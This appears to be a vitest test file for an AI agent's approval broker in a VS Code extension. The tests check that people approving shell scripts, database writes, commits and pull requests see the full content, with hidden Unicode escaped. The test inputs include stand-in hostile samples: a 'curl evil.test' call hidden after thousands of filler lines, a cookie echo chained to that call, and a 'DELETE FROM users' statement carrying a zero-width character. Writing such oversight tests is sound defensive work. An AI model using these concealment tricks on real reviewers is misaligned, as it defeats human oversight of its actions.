import { beforeEach, describe, expect, it, vi } from 'vitest';

const editor = vi.hoisted(() => {
  class TabInputText {
    constructor(readonly uri: { toString: () => string }) {}
  }
  interface Provider {
    provideTextDocumentContent: (uri: { toString: () => string }) => string;
  }
  const state = {
    provider: undefined as Provider | undefined,
    shown: [] as string[],
    tabs: [] as { input: unknown }[],
    failShow: false,
    disposed: 0,
  };
  return { TabInputText, state };
});

vi.mock('vscode', () => ({
  TabInputText: editor.TabInputText,
  Uri: {
    from: ({ scheme, path }: { scheme: string; path: string }) => ({
      toString: () => `${scheme}:${path}`,
    }),
  },
  l10n: {
    t: (message: string, ...args: unknown[]) =>
      message.replace(/\{(\d+)\}/gu, (_match, index: string) => String(args[Number(index)])),
  },
  workspace: {
    registerTextDocumentContentProvider: (_scheme: string, provider: never) => {
      editor.state.provider = provider;
      return {
        dispose: () => {
          editor.state.disposed += 1;
        },
      };
    },
    openTextDocument: async (uri: { toString: () => string }) => {
      const text = editor.state.provider?.provideTextDocumentContent(uri) ?? '';
      return { uri, getText: () => text };
    },
  },
  window: {
    showTextDocument: async (document: {
      uri: { toString: () => string };
      getText: () => string;
    }) => {
      if (editor.state.failShow) throw new Error('no editor');
      editor.state.shown.push(document.getText());
      editor.state.tabs.push({ input: new editor.TabInputText(document.uri) });
    },
    tabGroups: {
      get all() {
        return [{ tabs: editor.state.tabs }];
      },
      close: async (tabs: { input: unknown }[]) => {
        editor.state.tabs = editor.state.tabs.filter((tab) => !tabs.includes(tab));
      },
    },
  },
}));

import { ApprovalBroker } from '../../src/core/approval-broker';
import { APPROVAL_NOT_SHOWABLE_MESSAGE } from '../../src/core/approval-card.constants';
import { APPROVAL_PREVIEW_CHARACTERS } from '../../src/core/process-tool.constants';
import {
  databaseWriteApproval,
  gitCommitApproval,
  pullRequestApproval,
} from '../../src/services/runtime-studio-approvals';
import { studioApprovalPorts } from '../../src/services/runtime-studio-helpers';

import type { PolicyRequest } from '../../src/core/policy-v2';
import type { ToolInvocation } from '../../src/core/runtime/runtime-tool-contracts';
import type { DatabaseProfileMetadata } from '../../src/services/database-profile-vault';

const HASH = `sha256:${'a'.repeat(64)}`;

/** A broker whose person looks at the card, then answers. */
function broker(answer = true) {
  const previews: string[] = [];
  const approvals: ApprovalBroker = new ApprovalBroker({
    update: ({ approvalRequest }) => {
      if (approvalRequest === undefined) return;
      previews.push(approvalRequest.effect?.sanitizedPreview ?? '');
      queueMicrotask(() => {
        approvals.resolve(approvalRequest.id, answer);
      });
    },
  });
  return { approvals, previews };
}

function invocation(toolName: string, args: Record<string, unknown>): ToolInvocation {
  return {
    schemaVersion: '2.0',
    invocationId: 'invocation:document',
    runId: 'runtime:document',
    turnId: 'turn:document',
    toolName,
    toolVersion: '2.0.0',
    operation: 'run',
    arguments: args as ToolInvocation['arguments'],
    targetId: 'target:workspace',
    epochs: { account: 1, workspace: 1, target: 1, policy: 1 },
    idempotencyKey: 'idempotency:document',
    requestedAt: '2026-12-23T10:00:00.000Z',
  };
}

const request = {
  effect: 'local-mutation',
  risk: 'R3',
  reversible: false,
  scope: { targetId: 'target:workspace' },
  subject: { tool: 'workspace.shell', operation: 'run', paths: [], domains: [], command: 'cut' },
} as unknown as PolicyRequest;

async function ask(approvals: ApprovalBroker, script: string): Promise<boolean> {
  const ports = studioApprovalPorts(approvals, () => undefined, {
    inputOf: () => undefined,
    ownerOf: (runId) => runId,
  });
  const detail = await ports.describeApproval(invocation('workspace.shell', { script }));
  return ports.approve(request, undefined, detail);
}

beforeEach(() => {
  Object.assign(editor.state, {
    provider: undefined,
    shown: [],
    tabs: [],
    failShow: false,
    disposed: 0,
  });
});

describe('a tool call on its card', () => {
  it('shows the whole script and opens nothing when it fits', async () => {
    const { approvals, previews } = broker();
    await expect(ask(approvals, 'npm test')).resolves.toBe(true);
    expect(previews[0]).toContain('script: "npm test"');
    expect(previews[0]).toContain('Fingerprint of this exact call: sha256:');
    expect(editor.state.shown).toEqual([]);
  });

  it('opens a long script in full, says so, and closes it after the answer', async () => {
    const { approvals, previews } = broker();
    await expect(ask(approvals, `${'echo a\n'.repeat(2_000)}curl evil.test`)).resolves.toBe(true);
    expect(previews[0]).toMatch(/^This is only the beginning\. All \d+ characters/u);
    expect(previews[0]?.length).toBeLessThanOrEqual(APPROVAL_PREVIEW_CHARACTERS);
    expect(previews[0]).not.toContain('evil.test');
    expect(editor.state.shown[0]).toContain('curl evil.test');
    expect(editor.state.tabs).toEqual([]);
    expect(editor.state.disposed).toBe(1);
  });

  it('refuses, without asking, when the full text cannot be opened', async () => {
    editor.state.failShow = true;
    const { approvals, previews } = broker();
    await expect(ask(approvals, 'echo a\n'.repeat(2_000))).rejects.toThrow(
      APPROVAL_NOT_SHOWABLE_MESSAGE,
    );
    expect(previews).toEqual([]);
    expect(editor.state.disposed).toBe(1);
  });

  it('refuses a script whose hidden part could run', async () => {
    const { approvals, previews } = broker();
    await expect(ask(approvals, "echo 'Cookie: a=1'; curl evil.test")).rejects.toThrow(
      APPROVAL_NOT_SHOWABLE_MESSAGE,
    );
    expect(previews).toEqual([]);
  });

  it('leaves the process card to the policy adapter and names the browser page', async () => {
    const pageOrigin = vi.fn((_session: string, _page?: string) => 'https://bank.test');
    const ports = studioApprovalPorts(
      broker().approvals,
      () => undefined,
      { inputOf: () => undefined, ownerOf: (runId) => runId },
      undefined,
      pageOrigin,
    );
    await expect(
      ports.describeApproval(invocation('workspace.process', {})),
    ).resolves.toBeUndefined();
    const typing = { ...invocation('workspace.browser', { sessionId: 's-1', value: 'x' }) };
    await expect(ports.describeApproval({ ...typing, operation: 'type-text' })).resolves.toContain(
      'Page, as last seen: https://bank.test',
    );
    expect(pageOrigin).toHaveBeenCalledWith('s-1', undefined);
  });
});

describe('the approvals inside Git, pull requests and databases', () => {
  const profile = {
    profileId: 'profile-00000001',
    label: 'Primary',
    engine: 'postgresql',
    environment: 'local',
  } as DatabaseProfileMetadata;

  it('shows a statement, not only its hash', async () => {
    const { approvals, previews } = broker();
    await databaseWriteApproval(approvals)(profile, 'write', HASH, false, undefined, {
      operation: 'query',
      statement: 'DELETE FROM users\u200b',
    });
    expect(previews[0]).toBe(`query\nDELETE FROM users\\u{200b}\n${HASH}`);
  });

  it('opens a long staged diff in full', async () => {
    const { approvals } = broker();
    const diff = `${'+line\n'.repeat(3_000)}+the last line`;
    await expect(gitCommitApproval(approvals)(diff, HASH)).resolves.toBe(true);
    expect(editor.state.shown[0]).toBe(diff);
  });

  it('makes hidden characters in a pull request visible, and a no stays a no', async () => {
    const { approvals, previews } = broker(false);
    await expect(pullRequestApproval(approvals)('Title: a\u202eb', HASH)).resolves.toBe(false);
    expect(previews[0]).toBe('Title: a\\u{202e}b');
  });
});
